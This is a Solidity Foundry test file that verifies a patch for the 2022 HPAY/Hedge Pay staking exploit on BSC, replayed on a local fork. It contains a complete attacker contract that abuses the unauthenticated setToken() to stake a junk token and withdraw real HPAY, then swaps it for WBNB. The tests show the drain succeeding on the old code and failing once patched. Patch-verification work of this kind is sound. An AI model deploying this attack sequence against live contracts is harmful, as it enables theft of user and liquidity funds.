//SPDX-License-Identifier: MIT
pragma solidity ^0.8.10;

// The PoC's junk token (SHITCOIN), the BONUS interface and the shared interfaces, reused unchanged.
import "./HPAY_exp.sol";

// Patch verification for HPAY / Hedge Pay (BSC, Oct 2022).
//
// The fix (patch/fix.diff): the public, unauthenticated setToken() is deleted from
// MintableAutoCompundRelockBonus, as HedgePay's post-incident implementation upgrade did.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/presets/MintableAutoCompundRelockBonus.sol) compiled with the on-chain
// contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
// It is etched over the implementation 0xE9bc03…, which the BONUS proxy delegates to.
//
// Run offline: _shared/run_poc.sh 2022-10-HPAY_exp --match-path test/HPAY_patch.sol -vv

interface IBonusView {
    function configuration()
        external
        view
        returns (uint256 rewardRate, uint256 startTime, uint256 minStake, uint256 maxStake, address stakingToken, address rewardsToken);
    function _balances(address account) external view returns (uint256);
    function locks(address account) external view returns (uint256);
    function stake(uint256 amount) external;
    function withdraw(uint256 amount) external;
}

/// The attack of test/HPAY_exp.sol as one contract: the same sequence the Playground's
/// synthetic exploit (HPAYDrain) runs. setToken(junk) -> stake junk -> setToken(HPAY) ->
/// withdraw 30M units in HPAY -> dump HPAY for WBNB.
contract HPAYAttacker {
    IERC20 constant HPAY = IERC20(0xC75aa1Fa199EaC5adaBC832eA4522Cff6dFd521A);
    IWBNB constant WBNB_TOKEN = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
    Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IMintableAutoCompundRelockBonus constant POOL =
        IMintableAutoCompundRelockBonus(0xF8bC1434f3C5a7af0BE18c00C675F7B034a002F0);

    function run() external {
        HPAY.approve(address(ROUTER), type(uint256).max);
        SHITCOIN shitcoin = new SHITCOIN();
        shitcoin.mint(100_000_000 * 1e18);

        POOL.setToken(address(shitcoin));
        shitcoin.approve(address(POOL), type(uint256).max);
        POOL.stake(shitcoin.balanceOf(address(this)));

        POOL.setToken(address(HPAY));
        POOL.withdraw(30_000_000 * 1e18);

        address[] memory path = new address[](2);
        path[0] = address(HPAY);
        path[1] = address(WBNB_TOKEN);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            HPAY.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }
}

contract HPAYPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe9bc03ef08e991a99f1bd095a8590499931dcc30.hex";
    address constant BONUS_IMPL = 0xE9bc03Ef08E991a99F1bd095a8590499931DcC30;
    address constant BONUS_PROXY = 0xF8bC1434f3C5a7af0BE18c00C675F7B034a002F0;
    address constant PAIR = 0xa0A1E7571F938CC33daD497849F14A0c98B30FD0;
    bytes32 constant SALT = keccak256("HPAY_patch");

    IERC20 constant HPAY = IERC20(0xC75aa1Fa199EaC5adaBC832eA4522Cff6dFd521A);
    IERC20 constant WBNB_TOKEN = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IBonusView constant BONUS = IBonusView(BONUS_PROXY);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 22_280_853);
        // The PoC rolls 1000 blocks so reward accrues; the Playground replays the whole
        // attack at fork block + 1000, and so does this test.
        vm.roll(block.number + 1000);
        vm.label(BONUS_PROXY, "BONUS");
        vm.label(BONUS_IMPL, "BONUS_IMPL");
        vm.label(address(HPAY), "HPAY");
        vm.label(address(WBNB_TOKEN), "WBNB");
        vm.label(PAIR, "WBNB_HPAY_PAIR");
    }

    function _applyPatch() internal {
        vm.etch(BONUS_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _stakingToken() internal view returns (address token) {
        (,,,, token,) = BONUS.configuration();
    }

    /// Control: on the original implementation the attacker drains the HPAY/WBNB pair.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWbnbBefore = WBNB_TOKEN.balanceOf(PAIR);
        HPAYAttacker attacker = new HPAYAttacker{salt: SALT}();
        attacker.run();
        uint256 profit = WBNB_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB lost", pairWbnbBefore - WBNB_TOKEN.balanceOf(PAIR), 18);
        assertGt(profit, 100 ether, "vulnerable pool should pay HPAY for junk");
    }

    /// The patched implementation: the first setToken() call reverts and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB_TOKEN.balanceOf(PAIR);
        uint256 poolHpayBefore = HPAY.balanceOf(BONUS_PROXY);
        uint256 hpaySupplyBefore = HPAY.totalSupply();

        HPAYAttacker attacker = new HPAYAttacker{salt: SALT}();
        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB_TOKEN.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: attacker HPAY", HPAY.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WBNB", WBNB_TOKEN.balanceOf(PAIR), 18);
        assertEq(WBNB_TOKEN.balanceOf(address(attacker)), 0, "no WBNB taken");
        assertEq(HPAY.balanceOf(address(attacker)), 0, "no HPAY paid out");
        assertEq(BONUS._balances(address(attacker)), 0, "no stake units credited");
        assertEq(WBNB_TOKEN.balanceOf(PAIR), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(HPAY.balanceOf(BONUS_PROXY), poolHpayBefore, "pool keeps its HPAY");
        assertEq(HPAY.totalSupply(), hpaySupplyBefore, "no HPAY minted");
        assertEq(_stakingToken(), address(HPAY), "staking token is still HPAY");
    }

    /// The patched pool still works for an honest HPAY staker: stake, wait out the lock, withdraw HPAY.
    function test_patched_stakeAndWithdrawHpay() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 10_000 ether;
        deal(address(HPAY), alice, amount);

        vm.startPrank(alice);
        HPAY.approve(BONUS_PROXY, type(uint256).max);
        BONUS.stake(amount);
        uint256 units = BONUS._balances(alice);
        emit log_named_decimal_uint("patched: alice stake units", units, 18);
        assertGt(units, 0, "stake credited");
        assertEq(HPAY.balanceOf(alice), 0, "HPAY moved into the pool");

        vm.warp(BONUS.locks(alice) + 1);
        vm.roll(block.number + 100);
        BONUS.withdraw(units);
        vm.stopPrank();

        uint256 got = HPAY.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice HPAY back", got, 18);
        assertGe(got, (units * 98) / 100, "alice is paid back her units in HPAY, minus the 2% unstake tax");
        assertLe(got, amount + amount / 10, "paid her stake (minus taxes) plus a small reward, nothing more");
        assertEq(_stakingToken(), address(HPAY), "staking token unchanged");
    }
}
